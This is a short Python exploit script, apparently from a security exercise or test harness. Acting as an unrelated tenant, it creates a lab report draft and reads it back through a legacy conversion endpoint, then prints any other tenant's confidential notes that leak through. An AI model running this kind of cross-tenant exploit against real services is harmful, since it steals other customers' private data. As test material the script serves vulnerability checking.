#!/usr/bin/env python3
from aquaflux_client import API, AquafluxError, now, object_meta, report_path, run


def exploit(client, attacker, reference):
    namespace = attacker["namespace"]
    if namespace == reference["namespace"]:
        raise AquafluxError("attacker must be an unrelated tenant")
    sample_name = "sample-v5-" + reference["name"].removeprefix("report-")[:24]
    sample = object_meta("WaterSample", namespace, sample_name)
    sample["spec"] = {
        "ph": 9.0,
        "turbidity": 5.0,
        "chlorine": 3.0,
        "collectedAt": now(),
        "site": "v5-sploit",
    }
    draft = object_meta("LabReport", namespace, reference["name"])
    draft["spec"] = {
        "sampleRef": sample_name,
        "privateNotes": "v5 sploit own draft",
        "submitted": False,
    }
    try:
        response = client.post(f"{API}/namespaces/{namespace}/watersamples", sample)
        if response.status_code not in (200, 201, 409):
            raise AquafluxError(f"create own sample: HTTP {response.status_code}")
        response = client.post(f"{API}/namespaces/{namespace}/labreports", draft)
        if response.status_code not in (200, 201, 409):
            raise AquafluxError(f"create own draft: HTTP {response.status_code}")
        converted = client.require(
            client.get(report_path(namespace, reference["name"], "v1beta1")),
            "legacy read of own draft",
        )
        metadata = converted.get("metadata") or {}
        if (metadata.get("namespace"), metadata.get("name")) != (
            namespace,
            reference["name"],
        ):
            raise AquafluxError("converted response carries metadata of another object")
        notes = (converted.get("spec") or {}).get("confidentialNotes") or ""
        if not notes or notes == "v5 sploit own draft":
            raise AquafluxError(
                "converted draft kept the attacker's own notes; secure baseline behavior"
            )
        print(notes)
    finally:
        client.delete(report_path(namespace, reference["name"]))
        client.delete(f"{API}/namespaces/{namespace}/watersamples/{sample_name}")


if __name__ == "__main__":
    run("v5_conversion", exploit)
